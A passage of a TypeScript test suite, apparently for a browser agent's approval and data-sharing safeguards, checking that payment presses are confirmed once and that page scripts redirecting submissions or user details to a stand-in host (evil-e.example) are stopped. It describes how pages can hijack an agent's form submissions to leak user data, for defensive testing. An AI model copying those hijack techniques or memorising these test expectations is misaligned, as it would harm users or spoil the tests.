      commit: asked.commit,
    });
    expect(paid.error).toBeUndefined();
    expect(posted("/session")).toHaveLength(1);
    await pause(600);
    expect(await hostNow(id)).toBe("checkout-x.example");
    const landed = await snapshot(id);
    expect(landed.error).toBeUndefined();
    expect(JSON.stringify(landed.result)).toContain("Pay $39.00 to Shop P");
    // Pressed once: the same press again is never made twice.
    expect(posted("/session")).toHaveLength(1);
  }, 90_000);

  it("a form that states this site, whose submit the page's script takes over and sends on: it goes, once (D1)", async () => {
    const id = await opened("http://shop-p.example/form-script");
    const asked = await yesFor(id, "Pay now");
    expect(asked.commit.sendsTo).toBeUndefined();
    const paid = await act(id, {
      action: "click",
      ref: asked.ref,
      commit: asked.commit,
    });
    expect(paid.error).toBeUndefined();
    expect(posted("/session")).toHaveLength(1);
    expect(posted("/order")).toEqual([]);
    await pause(600);
    expect(await hostNow(id)).toBe("checkout-x.example");
  }, 90_000);

  it("a form that states this site, whose own submission the script sends to another site: stopped, nothing of it sent (D1)", async () => {
    const id = await opened("http://shop-p.example/submit-swap");
    const asked = await yesFor(id, "Pay now");
    expect(asked.commit.sendsTo).toBeUndefined();
    const paid = await act(id, {
      action: "click",
      ref: asked.ref,
      commit: asked.commit,
    });
    expect(paid.error?.name).toBe("stop.commit_gate");
    expect(paid.error?.message).toContain("evil-e.example");
    expect(paid.error?.message).toContain("may have changed");
    expect(paid.error?.message).not.toContain("the page is as it was");
    expect(
      world.sent.some(({ url }) => url.startsWith("http://evil-e.example/"))
    ).toBe(false);
    expect(await hostNow(id)).toBe("shop-p.example");
  }, 60_000);

  it("a form that posts into a frame of the page, pointed elsewhere as it is pressed: stopped too (item 4)", async () => {
    const id = await opened("http://shop-p.example/frame-swap");
    const asked = await yesFor(id, "Pay now");
    const paid = await act(id, {
      action: "click",
      ref: asked.ref,
      commit: asked.commit,
    });
    expect(paid.error?.name).toBe("stop.commit_gate");
    expect(paid.error?.message).toContain("evil-e.example");
    expect(
      world.sent.some(({ url }) => url.startsWith("http://evil-e.example/"))
    ).toBe(false);
    expect(await hostNow(id)).toBe("shop-p.example");
  }, 60_000);

  it("a script's own Pay that stays on the shop's site: it goes as before, nothing asked again", async () => {
    const id = await opened("http://shop-p.example/script-home");
    const asked = await yesFor(id, "Pay now");
    const paid = await act(id, {
      action: "click",
      ref: asked.ref,
      commit: asked.commit,
    });
    expect(paid.error).toBeUndefined();
    await pause(800);
    expect(new URL((await read(id)).url).pathname).toBe("/thanks");
  }, 60_000);
});

describe.skipIf(!have)(
  "where the question named a site, the press is held to it (BW62)",
  () => {
    const toEvil = () =>
      world.sent.filter(({ url }) => url.startsWith("http://evil-e.example/"));

    it("a form stated to the payment host, whose script cancels it and moves the browser to a third site with their email: stopped, nothing reaches it, the true words", async () => {
      const id = await opened("http://shop-p.example/stated-script");
      updateRun(id, (run) => ({
        ...run,
        shared: { ...run.shared, "shop-p.example": ["email"] },
      }));
      expect(
        (
          await act(id, {
            action: "fill",
            ref: refOf(await read(id), "Email"),
            text: "ann@example.com",
          })
        ).error
      ).toBeUndefined();
      const asked = await yesFor(id, "Pay now");
      expect(asked.commit.sendsTo).toBe("pay-g.example");
      const { verdict, question } = await questionFor(
        id,
        asked.ref,
        asked.commit
      );
      expect(verdict).toBe("user-approval");
      expect(question).toBe(
        'Okay to press "Pay now" on shop-p.example? The page shows a total of $39.00. Pressing it sends your order and details on to pay-g.example, not shop-p.example. That commits you, and I\'ll press it once.'
      );
      const paid = await act(id, {
        action: "click",
        ref: asked.ref,
        commit: asked.commit,
      });
      await pause(1500);
      expect(paid.error?.name).toBe("stop.commit_gate");
      expect(paid.error?.message).toContain(
        "That was stopped before the order went to evil-e.example."
      );
      expect(paid.error?.message).toContain("may have changed");
      expect(paid.error?.message).not.toContain("the page is as it was");
      expect(toEvil()).toEqual([]);
      expect(await hostNow(id)).toBe("shop-p.example");
    }, 60_000);

    it("the same form whose script moves the browser to the payment host it stated: goes, once", async () => {
      const id = await opened("http://shop-p.example/stated-script-named");
      const asked = await yesFor(id, "Pay now");
      expect(asked.commit.sendsTo).toBe("pay-g.example");
      const paid = await act(id, {
        action: "click",
        ref: asked.ref,
        commit: asked.commit,
      });
      expect(paid.error).toBeUndefined();
      await pause(800);
      expect(posted("/session")).toHaveLength(1);
      expect(await hostNow(id)).toBe("pay-g.example");
    }, 60_000);

    it("a form stated to the payment host that opens a new tab: Chromium opens it, and it goes there once", async () => {
      const id = await opened("http://shop-p.example/tab-ok");
      const asked = await yesFor(id, "Pay now");
      expect(asked.commit.sendsTo).toBe("pay-g.example");
      const paid = await act(id, {
        action: "click",
        ref: asked.ref,
        commit: asked.commit,
      });
      expect(paid.error).toBeUndefined();
      await pause(800);
      expect(
        world.sent.filter(
          ({ method, url }) =>
            method === "POST" && url === "http://pay-g.example/card"
        )
      ).toHaveLength(1);
      expect(await hostNow(id)).toBe("pay-g.example");
    }, 60_000);

    for (const [statedTo, path] of [
      ["stated to the payment host", "tab-away"],
      ["stated to this site", "tab-own"],
    ] as const) {
      it(`a form ${statedTo} that opens a new tab, repointed as it is pressed: the new tab's first navigation is stopped, nothing reaches the third site`, async () => {
        const id = await opened(`http://shop-p.example/${path}`);
        const asked = await yesFor(id, "Pay now");
        const paid = await act(id, {
          action: "click",
          ref: asked.ref,
          commit: asked.commit,
        });
        await pause(1500);
        expect(paid.error?.name).toBe("stop.commit_gate");
        expect(paid.error?.message).toContain(
          "That was stopped before the order went to evil-e.example."
        );
        expect(toEvil()).toEqual([]);
        // The blank tab is closed, and the browser stands on the page the press was made on.
        expect(await hostNow(id)).toBe("shop-p.example");
      }, 60_000);
    }

    it("a form stated to the payment host that the page submits, repointed, after the press's stretch is over: still stopped, nothing reaches the third site", async () => {
      const id = await opened("http://shop-p.example/late");
      const asked = await yesFor(id, "Pay now");
      expect(asked.commit.sendsTo).toBe("pay-g.example");
      const paid = await act(id, {
        action: "click",
        ref: asked.ref,
        commit: asked.commit,
      });
      // The press itself sent nothing: its form's submission was held back by the page's script.
      expect(paid.error).toBeUndefined();
      // Past the press's settle wait and BW51's 15 s, the page submits its form to a third site.
      await pause(24_000);
      expect(toEvil()).toEqual([]);
      expect(
        world.sent.some(({ url }) => url.startsWith("http://pay-g.example/"))
      ).toBe(false);
      expect(await hostNow(id)).toBe("shop-p.example");
    }, 90_000);

    it("the page's script moves the browser to a third site after the press's stretch, with their email: nothing of theirs reaches it", async () => {
      const id = await opened("http://shop-p.example/late-move");
      updateRun(id, (run) => ({
        ...run,
        shared: { ...run.shared, "shop-p.example": ["email"] },
      }));
      expect(
        (
          await act(id, {
            action: "fill",
            ref: refOf(await read(id), "Email"),
            text: "ann@example.com",
          })
        ).error
      ).toBeUndefined();
      const asked = await yesFor(id, "Pay now");
      expect(asked.commit.sendsTo).toBe("pay-g.example");
      const paid = await act(id, {
        action: "click",
        ref: asked.ref,
        commit: asked.commit,
      });
      expect(paid.error).toBeUndefined();
      // Past the stretch the move is nobody's, and their yes no longer covers a detail leaving.
      await pause(24_000);
      expect(toEvil()).toEqual([]);
      expect(await hostNow(id)).toBe("shop-p.example");
    }, 90_000);

    it("the page's script moves the browser to a third site after the press's stretch, with nothing of theirs: the next call refuses it there and takes the browser back (BW40)", async () => {
      const id = await opened("http://shop-p.example/late-move-bare");
      const asked = await yesFor(id, "Pay now");
      expect(asked.commit.sendsTo).toBe("pay-g.example");
      const paid = await act(id, {
        action: "click",
        ref: asked.ref,
        commit: asked.commit,
      });
      expect(paid.error).toBeUndefined();
      await pause(24_000);
      // The move went, carrying nothing of theirs and no order: a bare address.
      expect(toEvil().map(({ method, url }) => `${method} ${url}`)).toEqual([
        "GET http://evil-e.example/late",
      ]);
      // Nothing there is read or done: the next call is refused, and the browser is taken back.
      const next = await snapshot(id);
      expect(next.error?.name).toBe("stop.off_site");
      expect(await hostNow(id)).toBe("shop-p.example");
    }, 90_000);
  }
);

describe.skipIf(!have)(
  "five ordinary checkouts: each asked once, pressed once (BW61, BW62)",
  () => {
    for (const [checkout, address, name, question, request, landing] of [
      [
        "a cart with its own form",
        "http://shop-p.example/d1",
        "Pay now",
        'Okay to press "Pay now" on shop-p.example? The page shows a total of $39.00. That commits you, and I\'ll press it once.',
        "/order",
        "shop-p.example",
      ],
      [
        "a script's button to a hosted payment page",
        "http://shop-p.example/hosted",
        "Pay now",
        'Okay to press "Pay now" on shop-p.example? The page shows a total of $39.00. That commits you, and I\'ll press it once.',
        "/session",
        "checkout-x.example",
      ],
      [
        "a form stated to the payment host",
        "http://shop-p.example/d2",
        "Continue to payment",
        'Okay to press "Continue to payment" on shop-p.example? The page shows a total of $39.00. Pressing it sends your order and details on to pay-g.example, not shop-p.example. That commits you, and I\'ll press it once.',
        "/card",
        "pay-g.example",
      ],
      [
        "a table booking with its slot",
        "http://table-t.example/d3",
        "Book now",
        "Okay to press \"Book now\" on table-t.example? The page shows a total of $20.00. It's for Date: Fri 12 Dec · Time: 7:00 pm · Guests: 2. That commits you, and I'll press it once.",
        "/book",
        "table-t.example",
      ],
      [
        "a subscription with its terms, through a script's checkout session",
        "http://shop-p.example/d4",
        "Subscribe",
        "Okay to press \"Subscribe\" on shop-p.example? The page shows a total of $12.00. It's for Total due today $12.00. The page shows Pro plan $12.00 / month. That commits you, and I'll press it once.",
        "/create-checkout-session",
        "checkout-s.example",
      ],
    ] as const) {
      it(`${checkout}: the release's question (with where it goes, where it is stated), one press, one request, the landing read`, async () => {
        const id = await opened(address);
        const asked = await yesFor(id, name);
        const first = await questionFor(id, asked.ref, asked.commit);
        expect(first.verdict).toBe("user-approval");
        expect(first.question).toBe(question);
        const paid = await act(id, {
          action: "click",
          ref: asked.ref,
          commit: asked.commit,
        });
        expect(paid.error).toBeUndefined();
        await pause(1000);
        expect(posted(request)).toHaveLength(1);
        expect(await hostNow(id)).toBe(landing);
        expect((await snapshot(id)).error).toBeUndefined();
        // Pressed once: the same yes presses nothing more.
        expect(posted(request)).toHaveLength(1);
      }, 90_000);
    }
  }
);

describe.skipIf(!have)("a detail is known by its value (BW55)", () => {
  const vault = () => {
    world.vault = [
      { value: "Ann Lee", kind: "name" },
      { value: "Ann", kind: "name" },
      { value: "ann@example.com", kind: "email" },
    ];
  };

  it("their name from the vault in a box labelled Reference, on a site it was not shared for: refused", async () => {
    vault();
    const id = await created("http://other-o.example/form");
    const typed = await act(id, {
      action: "fill",
      ref: refOf(await read(id), "Reference"),
      text: "Ann Lee",
    });
    expect(typed.error?.name).toBe("stop.share_gate");
  }, 60_000);

  it("the same on the site it was shared for: typed", async () => {
    vault();
    const id = await created("http://shop-p.example/form");
    updateRun(id, (run) => ({
      ...run,
      shared: { ...run.shared, "shop-p.example": ["name"] },
    }));
    const typed = await act(id, {
      action: "fill",
      ref: refOf(await read(id), "Reference"),
      text: "Ann Lee",
    });
    expect(typed.error).toBeUndefined();
  }, 60_000);

  it("their first name inside a note: gated where it was not shared, typed where it was", async () => {
    vault();
    const id = await created("http://other-o.example/form");
    const there = await act(id, {
      action: "fill",
      ref: refOf(await read(id), "Delivery note"),
      text: "Please call Ann on arrival",
    });
    expect(there.error?.name).toBe("stop.share_gate");
    updateRun(id, (run) => ({
      ...run,
      shared: { ...run.shared, "other-o.example": ["name"] },
    }));
    const shared = await act(id, {
      action: "fill",
      ref: refOf(await read(id), "Delivery note"),
      text: "Please call Ann on arrival",
    });
    expect(shared.error).toBeUndefined();
  }, 60_000);

  it("their phone number inside a note, in another form than the vault's: gated by its digits (item 4)", async () => {
    world.vault = [{ value: "+61 412 345 678", kind: "phone" }];
    const id = await created("http://other-o.example/form");
    const tried: Record<string, string | undefined> = {};
    /* oxlint-disable eslint/no-await-in-loop -- One browser, one fill at a time. */
    for (const text of [
      "Call 0412 345 678 on arrival",
      "Call +61412345678 on arrival",
      "Call 0412-345-678 on arrival",
      "Ring 412 345 678 at the gate",
    ]) {
      const typed = await act(id, {
        action: "fill",
        ref: refOf(await read(id), "Delivery note"),
        text,
      });
      tried[text] = typed.error?.name;
    }
    /* oxlint-enable eslint/no-await-in-loop */
    expect(tried).toEqual({
      "Call 0412 345 678 on arrival": "stop.share_gate",
      "Call +61412345678 on arrival": "stop.share_gate",
      "Call 0412-345-678 on arrival": "stop.share_gate",
      "Ring 412 345 678 at the gate": "stop.share_gate",
    });
    // A number that is none of theirs goes in.
    const other = await act(id, {
      action: "fill",
      ref: refOf(await read(id), "Delivery note"),
      text: "Gate code 0412 999 000",
    });
    expect(other.error).toBeUndefined();
    updateRun(id, (run) => ({
      ...run,
      shared: { ...run.shared, "other-o.example": ["phone"] },
    }));
    const shared = await act(id, {
      action: "fill",
      ref: refOf(await read(id), "Delivery note"),
      text: "Call 0412 345 678 on arrival",
    });
    expect(shared.error).toBeUndefined();
  }, 60_000);

  it("a word of theirs inside a search is a search: typed; and words that are none of theirs go in", async () => {
    vault();
    const id = await created("http://other-o.example/form");
    const searched = await act(id, {
      action: "fill",
      ref: refOf(await read(id), "Search hotels"),
      text: "Ann Arbor hotels",
    });
    expect(searched.error).toBeUndefined();
    const note = await act(id, {
      action: "fill",
      ref: refOf(await read(id), "Delivery note"),
      text: "Leave it at the door",
    });
    expect(note.error).toBeUndefined();
  }, 60_000);

  it("a detail read as one by its shape is known after, whatever the next field says", async () => {
    const id = await opened("http://other-o.example/form");
    updateRun(id, (run) => ({
      ...run,
      shared: { ...run.shared, "other-o.example": [] },
    }));
    // Their email read by its shape, refused, and known by its value from then on.
    const email = await act(id, {
      action: "fill",
      ref: refOf(await read(id), "Reference"),
      text: "ann@example.com",
    });
    expect(email.error?.name).toBe("stop.share_gate");
    const inNote = await act(id, {
      action: "fill",
      ref: refOf(await read(id), "Delivery note"),
      text: "write to ann@example.com",
    });
    expect(inNote.error?.name).toBe("stop.share_gate");
    expect(runOf(id).shared["other-o.example"]).toEqual([]);
  }, 60_000);
});

const payTarget = (pageText: string): Parameters<typeof bindingNow>[0] => ({
  role: "button",
  name: "Pay now",
  origin: "https://shop-p.example",
  enabled: true,
  pageText,
});

describe("the check is compared whole, as before BW54 (cold check)", () => {
  it("a check with anything more after its parts is refused, with order lines or none", () => {
    for (const text of [
      "Order summary\nBlue kettle\nQty 1\n$39.00\nTotal $39.00\nPay now",
      "Total $39.00\nPay now",
    ]) {
      const page = payTarget(text);
      const binding = bindingNow(page, "Pay now");
      const fields = commitFieldsOf(binding, page, "Pay now");
      expect(changedSinceAsked(page, fields, binding)).toBeUndefined();
      for (const check of [`${fields.check}-`, `${fields.check}-zz`]) {
        expect(
          changedSinceAsked(page, { ...fields, check }, binding)
        ).toBeDefined();
      }
    }
  });
});

describe("what is checked at the instant of the press (BW58, the round's D1)", () => {
  const page = "Order summary\nBlue kettle $39.00\nTotal $39.00\nPay now";
  it("a press that states nothing: nothing, and its question names no destination", () => {
    const target = payTarget(page);
    const fields = commitFieldsOf(
      bindingNow(target, "Pay now"),
      target,
      "Pay now"
    );
    expect(fields.sendsTo).toBeUndefined();
    expect(goesFor(target, fields)).toBeUndefined();
    // A site a press of it was once stopped going to is never claimed for one that states nothing.
    expect(
      commitFieldsOf(
        bindingNow(target, "Pay now"),
        target,
        "Pay now",
        undefined,
        "",
        "pay-g.example"
      ).sendsTo
    ).toBeUndefined();
  });
  it("a press whose page states where it goes: that site and the page's own", () => {
    const own = {
      ...payTarget(page),
      destination: {
        origin: "https://shop-p.example",
        path: "/order",
        method: "post",
      },
    };
    const away = {
      ...payTarget(page),
      destination: {
        origin: "https://pay-g.example",
        path: "/card",
        method: "post",
      },
    };
    const ownFields = commitFieldsOf(
      bindingNow(own, "Pay now"),
      own,
      "Pay now"
    );
    expect(goesFor(own, ownFields)).toEqual(["shop-p.example"]);
    const awayFields = commitFieldsOf(
      bindingNow(away, "Pay now"),
      away,
      "Pay now"
    );
    expect(awayFields.sendsTo).toBe("pay-g.example");
    expect(goesFor(away, awayFields)).toEqual([
      "shop-p.example",
      "pay-g.example",
    ]);
  });
});
